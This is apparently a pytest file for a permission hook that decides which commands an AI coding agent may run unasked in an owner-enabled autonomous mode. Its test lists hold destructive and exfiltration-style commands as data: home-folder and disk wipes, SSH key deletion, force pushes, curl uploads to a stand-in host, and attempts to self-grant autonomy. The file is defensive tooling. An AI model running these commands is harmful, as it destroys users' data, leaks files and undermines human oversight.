"""A window that works alone: the owner has switched that on, on the page. After a post it may still
push, merge and delete what belongs to a project without a yes. Everything else asks as before.
"""

from __future__ import annotations

import os
import re

import pytest
from perch import catch, home
from perch.catch import (
    CHANGES,
    DELETES,
    ITSELF,
    PUBLISHES,
    PUSHES,
    SENDS,
    THROWS_AWAY,
)
from test_catch import ASK, ASK_POWERSHELL, PASS, PASS_POWERSHELL, all_of, folders  # noqa: F401

ME = os.getpid()
PULL = re.compile(r"\b[pm]r( -R \S+)? (create|merge)\b")


@pytest.fixture
def app(tmp_path, monkeypatch):
    """A project in somebody's home folder. For the catch nothing here is temporary."""
    person = tmp_path / "sam"
    for folder in ("app/src", "app/vendor/lib/.git", "app/.git", "shop/.git"):
        (person / "Projects" / folder).mkdir(parents=True)
    monkeypatch.setattr(catch, "TEMPORARY", ())
    monkeypatch.delenv("TMPDIR", raising=False)
    monkeypatch.setenv("HOME", str(person))
    monkeypatch.setenv("USERPROFILE", str(person))
    return person / "Projects" / "app"


def reason(command, cwd, tool="Bash", alone=True):
    return catch.reason(tool, {"command": command}, str(cwd), "/scratch", alone)


GOES = [
    # pushes
    *["git push", "git push -u origin x", "git push origin HEAD:refs/heads/x", "git push -q"],
    *[
        "git push --force-with-lease origin x",
        "git -C ../shop push",
        "git push -o ci.skip origin x",
    ],
    *["git add -A && git commit -m 'x' && git push", 'git push -u origin "$BRANCH"'],
    # pull requests
    *["gh pr create --fill", "gh pr create -t x -b y --draft", "gh pr merge 5 --squash -d"],
    *["gh pr merge --auto --merge", "gh -R a/b pr merge 5", "gh pr -R a/b merge 5"],
    *["glab mr create --fill", "glab mr merge 5"],
    "git push -u origin x && gh pr create --title 'x' --body \"$(cat <<'EOF'\nTwo\nlines\nEOF\n)\"",
    # files of its project
    *["rm notes.md", "rm -f a b", "rm -rf src/old", "rm -r src/*.tmp", "rm -rf src", "unlink x"],
    *["cd src && rm -rf old", "cd src; ls; rm -rf old", "rm -rf ./src/old", "rmdir src/old"],
    *["rm -rf ~/Projects/app/src", 'rm -rf "$HOME/Projects/app/src"', "rm -rf src/*/old"],
    *["rm .git/index.lock", "rm *.md", "rm -rf vendor/lib/src", 'rm "src/two words.md"'],
    *["bash -c 'rm x'", "S=src; rm -rf $S/old", "for d in src docs; do rm -rf $d; done"],
    *["trash src/old", "npx rimraf src/old", "rsync -a --delete a/ src/", "find src -delete"],
    *["find . -name '*.bak' -delete", "find . -name '*.bak' -exec rm {} +"],
    # one file at a time that it can't name
    *["for f in *.log; do rm $f; done", "ls *.tmp | xargs rm", 'rm "$F"', "rm -f $(cat list)"],
    # work in git
    *["git reset --hard origin/x", "git checkout -- x", "git restore x", "git clean -fd"],
    *["git branch -D x", "git stash drop", "git tag -d v1", "git rm -rf src", "git switch -C x"],
    *["git checkout .", "cd src && git checkout -- x", "git -C src restore ."],
]

ASKS = {
    DELETES: [
        # all of a project, of the home folder or of one of its main folders
        *["rm -rf .", "rm -rf ./", "rm -rf *", "rm -rf ./*", "rm *", "rm -rf ..", "rm -rf ../app"],
        *["rm -rf ~/Projects/app", "rm -rf ~/Projects", "rm -rf ~", 'rm -rf "$PWD"', "rm -rf /"],
        *["rm -rf ~/", "rm -rf ~/*", 'rm -rf "$HOME"', "rm -rf ${HOME}/Projects", "rm -rf src/.."],
        *["rm -rf /*", "rm ~/notes.txt", "rm -rf vendor/lib", "rm -rf ../*", "rm -rf src/../.."],
        *["rm -rf src/*/../../..", "rm -rf ~/Projects/*/src", "rm src/$X/../../../y"],
        *["find . -delete", "find . -mtime +30 -delete", "find ~ -name x -delete", "npx rimraf ."],
        *["rsync -a --delete a/ .", "rsync -a --delete a/ ../shop", "trash ../app"],
        # another project, where another window may work
        *["rm -rf ../shop/src", "rm ../shop/x", "rm -rf ~/Projects/shop/src", "cd ../shop && rm x"],
        # the history of a project, and what programs keep in the home folder
        *["rm -rf .git", "rm -rf .git/refs", "rm .git/config", "rm -rf ~/.ssh", "rm ~/.ssh/id_rsa"],
        *["rm ~/.zshrc", "rm -rf ~/.config/x/y", "rm ~/Library/Mail/x/y", "rm ~/.ssh/$X"],
        # somewhere else
        *["rm -rf ~/Documents/taxes/2026", "rm ~/Desktop/contract.pdf", "docker exec web rm -r x"],
        *["rm /etc/hosts", "rm -rf /srv/x/y", "rm -rf /Volumes/USB/x/y", "sudo rm -rf /opt/x"],
        # everything in it, and it can't tell where
        *['rm -rf "$DIR"', 'rm -rf "$DIR"/*', 'rm -rf "$DIR/x"', "ls | xargs rm -rf"],
        *["rm -rf $(cat list)", "rm -rf src/$X", "cd $X && rm -rf src", "find $X -delete"],
        *["for d in *; do rm -rf $d; done", "cd /gone && rm -rf src", "HOME=/x; rm -r $HOME/a/b/c"],
        # it isn't about files
        *["docker system prune", "docker volume rm v", "npm run infra:destroy", "crontab -r"],
        *["./delete-all-users.sh", "security delete-generic-password -s x", "brew uninstall x"],
        *["diskutil eraseDisk JHFS+ X disk2", "sudo dd if=x of=/dev/disk2", "make destroy"],
    ],
    PUSHES: [
        # these overwrite or delete something on the server
        *["git push --force", "git push -f origin x", "git push -uf origin x"],
        *["git push --mirror", "git push --prune origin", "git push --delete origin x"],
        *["git push origin +x", "git push origin main +x:y", "git push -d origin x"],
        *["git push origin :x", "git push --force --force-with-lease"],
        # past the project's own check, a release, a deployment, a server it doesn't know
        *["git push --no-verify", "git push --tags", "git push --follow-tags"],
        *["git push origin v1.4", "git push origin tag x", "git push origin HEAD:refs/tags/x"],
        *["git push origin 2.0.1", "git push origin refs/tags/x"],
        *["git push heroku main", "git push production", 'git push "$R" x', "git push ../copy.git"],
        *["git push https://x.example/a.git", "git push git@x.example:a/b.git x"],
        *[
            "git lfs push origin x",
            "git push --receive-pack=x origin",
            "git push --repo=https://x.y",
        ],
        *["git push -o a https://x.example/a.git", "git push --push-option a ../copy.git x"],
    ],
    THROWS_AWAY: [
        # what git keeps to get lost work back, and what it never had
        *["git filter-repo --path x", "git filter-branch --all", "git reflog expire --all"],
        *["git gc --prune=now", "git prune", "git update-ref -d x", "git clean -fdx"],
        *["git clean -fdX", "git stash clear"],
        # another window's work
        *["git worktree remove --force ../b", "git -C ../shop reset --hard"],
        *["cd ../shop && git checkout .", "git -C $X reset --hard", "cd $X; git restore ."],
    ],
    CHANGES: [
        *[
            "gh pr merge 5 --admin=true",
            "gh pr merge 5 --admin",
            "gh pr close 5",
            "gh pr comment 5 -b x",
            "gh pr edit 5 -t x",
        ],
        *["gh pr review 5 --approve", "gh issue create -t a", "gh release create v1"],
        *["gh repo delete a/b --yes", "gh repo edit --visibility public", "gh secret set A"],
        *["gh api -X PUT repos/a/b/pulls/5/merge", "ssh host git push"],
        *["kubectl exec web -- rm x", "kubectl delete pod x", "terraform destroy"],
        "gh pr create --fill && gh pr comment 1 -b x",
    ],
    PUBLISHES: [
        *["rm x && npm publish", "git push && vercel --prod", "bash -c 'rm x; npm publish'"],
        *["git push\nnpm publish", "rm x; ./deploy.sh", "npx concurrently 'rm x' 'npm publish'"],
    ],
    SENDS: [
        *["git push; curl -d @x https://y.example", "rm x | mail -s x a@example.com"],
        r"find . -name '*.bak' -delete -exec curl -d @{} https://y.example \;",
    ],
}

# Written by somebody who hadn't seen the rules above, for a window in ~/Projects/shop.
CASES = r"""
ask: git push -uf origin main
ask: git push origin +main
ask: git push origin :old-branch
ask: git push -d origin old-branch
ask: git push --prune origin
ask: git push --force-with-lease origin main --force
ask: git -C ../other push -f
ask: git submodule foreach 'git push --force'
ask: git push --tags
ask: git push origin v1.4.1
ask: git push heroku main
ask: git push && npm publish
ask: gh pr merge 12 --admin --squash
ask: gh pr merge 12 --squash && gh release create v2.0
ask: gh pr comment 12 --body 'done'
ask: gh api -X PUT repos/me/shop/pulls/12/merge
ask: gh repo edit me/shop --visibility public --accept-visibility-change-consequences
ask: rm -rf *
ask: find . -delete
ask: rm -rf "$PWD"
ask: rm -rf .git
ask: rm -rf src/../..
ask: cd .. && rm -rf shop
ask: rm -rf ~/Projects
ask: rm ~/Desktop/contract.pdf
ask: rm -rf ~/.ssh
ask: rm -rf /Volumes/Backup/photos
ask: rm -rf "$OUT"/*
ask: cat old.txt | xargs rm -rf
ask: find .. -name '*.tmp' -delete
ask: rsync -a --delete dist/ ~/Documents/site/
ask: git reflog expire --expire=now --all && git gc --prune=now
ask: touch ~/.perch/run/4711.alone
ask: cd ~/.perch/run && rm 4711.posts
ask: rm -rf dist && vercel deploy --prod
ask: supabase db push
ask: docker compose down -v
ask: ssh me@example.com 'cd app && git push'
ask: bash -c "$(cat next.sh)"
ask: claude -p 'go on' --dangerously-skip-permissions
go: git push -u origin feat/switch
go: git push 2>&1 | tail -3
go: cd ~/Projects/shop && git push
go: git -C ~/Projects/shop push -q origin 45c9696:refs/heads/build/shop; echo "push exit $?"
go: git push origin HEAD
go: git push --force-with-lease
go: git add -A && git commit -m 'fix: drop the old header' && git push
go: gh pr create --title 'Delete the old header' --body 'It removes the deploy step.'
go: gh pr create --title 'Fix' --body "$(cat body.md)"
go: gh pr merge 12 --squash --delete-branch
go: glab mr merge 7 --yes
go: rm -rf src/legacy
go: rm -rf "src/old parts"
go: rm ~/Projects/shop/src/old.ts
go: cd packages/web && rm -rf components/old
go: for f in one two; do rm "src/$f.ts"; done
go: find src -name '*.snap' -delete
go: git clean -fd && git restore .
go: git reset --hard origin/main
go: bash -c 'rm src/old.ts && git push'
"""


@pytest.mark.parametrize("command", GOES)
def test_push_merge_and_delete_go_without_a_yes(command, app):
    assert reason(command, app, alone=False)
    assert reason(command, app) is None


@pytest.mark.parametrize(("command", "what"), all_of(ASKS))
def test_what_is_more_than_that_still_asks(command, what, app):
    assert reason(command, app) == what
    assert reason(command, app, alone=False)


def test_what_somebody_else_expects(app):
    shop = app.parent / "shop"
    (shop / "packages" / "web").mkdir(parents=True)
    lines = CASES.strip().splitlines()
    assert len(lines) == 60
    for line in lines:
        wanted, command = line.split(": ", 1)
        assert reason(command, shop, alone=False), command
        assert (reason(command, shop) is None) == (wanted == "go"), line


@pytest.mark.parametrize(
    ("command", "what"),
    [
        (command, what)
        for command, what in all_of(ASK)
        if what not in (DELETES, THROWS_AWAY, PUSHES) and not PULL.search(command)
    ],
)
def test_nothing_else_changes(command, what, app):
    assert reason(command, "/work/app") == what


@pytest.mark.parametrize("command", PASS)
def test_what_went_before_still_goes(command):
    assert reason(command, "/work/app") is None


def test_in_powershell_too(app):
    for command, goes in (
        ("Remove-Item x", True),
        ("Remove-Item -Recurse -Force src\\old", True),
        ("git push", True),
        ("Remove-Item -Recurse .", False),
        ("Remove-Item -Recurse $x", False),
        ("Remove-Item ~/.ssh/id_rsa", False),
        ("Remove-AzResourceGroup x", False),
        ("Clear-RecycleBin", False),
        ("[IO.File]::Delete('x')", False),
        ("git push; npm publish", False),
    ):
        assert (reason(command, app, "PowerShell") is None) == goes, command
    for command, what in all_of(ASK_POWERSHELL):
        if what not in (DELETES, THROWS_AWAY, PUSHES) and not PULL.search(command):
            assert reason(command, "/work/app", "PowerShell") == what, command


@pytest.mark.parametrize("command", PASS_POWERSHELL)
def test_what_went_before_still_goes_in_powershell(command):
    assert reason(command, "/work/app", "PowerShell") is None


def test_a_window_in_the_home_folder_can_work_on_any_project(app):
    person = app.parent.parent
    for command in (
        "rm -rf Projects/app/src",
        "cd Projects/shop; rm x",
        "git -C Projects/app rm -f x",
    ):
        assert reason(command, person) is None, command
    for command in (
        "rm -rf Projects",
        "rm -rf Projects/app",
        "rm notes.txt",
        "rm -r Projects/new/x",
    ):
        assert reason(command, person) == DELETES, command
        assert reason(command, person.parent) == DELETES, command


def test_a_home_folder_kept_in_git_is_no_project(app):
    person = app.parent.parent
    (person / ".git").mkdir()
    for command in ("rm -rf Documents/x", "rm notes.txt", "rm -rf .ssh/x"):
        assert reason(command, person) == DELETES, command
    assert reason("rm -rf Projects/app/src", person) is None


def test_without_git_only_single_files_go(app):
    plain = app.parent / "notes"
    (plain / "old").mkdir(parents=True)
    assert reason("rm x", plain) is None and reason("rm old/x *.md", plain) is None
    for command in ("rm -rf old", "rm *", "rm ../x", "rm -rf ../app/src", "git reset --hard"):
        assert reason(command, plain), command


def test_a_window_above_its_projects(app):
    assert reason("rm -rf app/src", app.parent) is None
    for command in ("rm -rf app", "rm -rf new"):
        assert reason(command, app.parent) == DELETES, command


def test_a_project_outside_the_home_folder(app):
    site = app.parent.parent.parent / "srv" / "site"
    (site / ".git").mkdir(parents=True)
    assert reason("rm -rf src", site) is None
    for command in ("rm -rf .", "rm -rf ../b", f"rm -rf {site}", f"rm -rf {site.parent}"):
        assert reason(command, site) == DELETES, command
    assert reason("rm x", "/") == DELETES


def test_when_it_cant_tell_where_it_is_only_single_files_go():
    assert reason("rm x", "") is None
    for command in ("rm -rf src", "rm ../x", "rm *", "rm -rf ."):
        assert reason(command, "") == DELETES, command


@pytest.mark.skipif(os.name == "nt", reason="links need special rights there")
def test_a_link_leads_where_it_leads(app):
    (app / "outside").symlink_to(app.parent.parent)
    assert reason("rm -rf outside/Projects", app) == DELETES
    assert reason("rm -rf outside/*", app) == DELETES
    assert reason("rm outside", app) is None  # only the link goes


@pytest.mark.parametrize(
    ("tool", "given", "goes"),
    [
        ("mcp__x__create_pull_request", {}, True),
        ("mcp__x__merge_pull_request", {}, True),
        ("mcp__x__mergePullRequest", {}, True),
        ("mcp__x__push_files", {}, True),
        ("Monitor", {"command": "git push"}, True),
        ("ExitWorktree", {"action": "remove", "discard_changes": True}, True),
        ("mcp__x__create_pull_request_review", {}, False),
        ("mcp__x__delete_file", {}, False),
        ("mcp__x__merge_contacts", {}, False),
        ("mcp__x__push_notification", {}, False),
        ("mcp__x__send_message", {}, False),
        ("mcp__x__execute_sql", {"query": "DELETE FROM t"}, False),
        ("Monitor", {"command": "npm publish"}, False),
        ("Artifact", {"file_path": "x.html"}, False),
        ("CodeHost", {"action": "comment"}, False),
    ],
)
def test_other_tools(tool, given, goes, app):
    assert (catch.reason(tool, given, str(app), "", True) is None) == goes
    assert catch.reason(tool, given, str(app), "")


# who switches it on: only the page


@pytest.mark.parametrize("alone", [True, False])
def test_a_command_that_touches_the_marks_of_the_windows_asks(alone, app):
    for command in (
        "touch ~/.perch/run/123.alone",
        'touch "$HOME/.perch/run/$CLAUDE_PID.alone"',
        "cd ~/.perch/run && touch 1.alone",
        "echo > ~/.perch/run/1.typed",
        "rm ~/.perch/run/1.posts",
        "cp x ~/.perch//run/1.alone",
        'touch "$PERCH_HOME/run/1.alone"',
        'touch "${PERCH_HOME}/run/1.alone"',
        "bash -c 'touch ~/.perch/run/1.alone'",
        'python3 -c \'open("/Users/x/.perch/run/1.alone", "w")\'',
        "cd ~/.perch && touch run/1.alone",
        "cd ~ && touch .perch/run/1.alone",
        "p=~/.perch; touch $p/run/1.alone",
        "python3 -c \"(Path.home() / '.perch' / 'run' / '1.alone').touch()\"",
        "mv ~/.perch/run ~/.perch/old",
        "mv ~/.perch ~/perch-old",
    ):
        assert reason(command, app, alone=alone) == ITSELF, command
    assert reason("New-Item ~\\.perch\\run\\1.alone", app, "PowerShell", alone) == ITSELF
    for command in (
        "ls -la ~/.perch/run",
        "cat ~/.perch/server.log",
        "ls ~/.perch/run | wc -l",
        "PERCH_HOME=$PWD/x python3 -m pytest tests/test_alone.py",
        "cp ~/.perch/feed.db ~/Desktop/",
        "mv shop.perch run/",
        "git commit -m 'The marks are in ~/.perch/run'",
    ):
        assert reason(command, app, alone=alone) is None, command


@pytest.mark.parametrize("tool", ["Write", "Edit"])
def test_writing_into_perchs_own_folder_asks(tool, app):
    for name in ("run/1.alone", "run/../feed.db", "key"):
        given = {"file_path": f"{home.home()}/{name}"}
        assert catch.reason(tool, given, str(app), "", True) == ITSELF, name
    assert catch.reason(tool, {"file_path": f"{app}/run/1.alone"}, str(app), "", True) is None


# what the window's own mark does


def answer(command="git push", mode="default", **more):
    event = {"hook_event_name": "PreToolUse", "tool_name": "Bash", "permission_mode": mode}
    return catch.answer({**event, "tool_input": {"command": command}, "cwd": "/work/app", **more})


def test_the_mark_of_this_window_counts_and_no_other(monkeypatch):
    monkeypatch.setenv("CLAUDE_PID", str(ME))
    assert answer()
    catch.set_alone(ME + 1, True)
    assert answer()
    catch.set_alone(ME, True)
    assert catch.works_alone(ME)
    assert answer() is None and answer(mode="dontAsk") is None
    assert answer(agent_id="a1") is None  # its subagents work for the same job
    assert answer("npm publish")["hookSpecificOutput"]["permissionDecision"] == "ask"
    catch.set_alone(ME, False)
    assert answer() and not catch.works_alone(ME)
    catch.set_alone(ME, False)  # twice is fine


def test_without_a_window_nothing_is_switched_on():
    catch.set_alone(0, True)
    home.run_file(0, "alone").unlink()
    assert answer()


def test_when_the_mark_cant_be_read_it_asks(monkeypatch):
    def broken(pid):
        raise OSError

    monkeypatch.setattr(catch, "works_alone", broken)
    assert answer()["hookSpecificOutput"]["permissionDecision"] == "ask"


def test_it_lasts_through_clear_and_ends_with_the_talk():
    catch.set_alone(ME, True)
    catch.reset(ME, on=False, same_window=True)
    assert catch.works_alone(ME)
    catch.reset(ME, on=True)
    assert not catch.works_alone(ME)
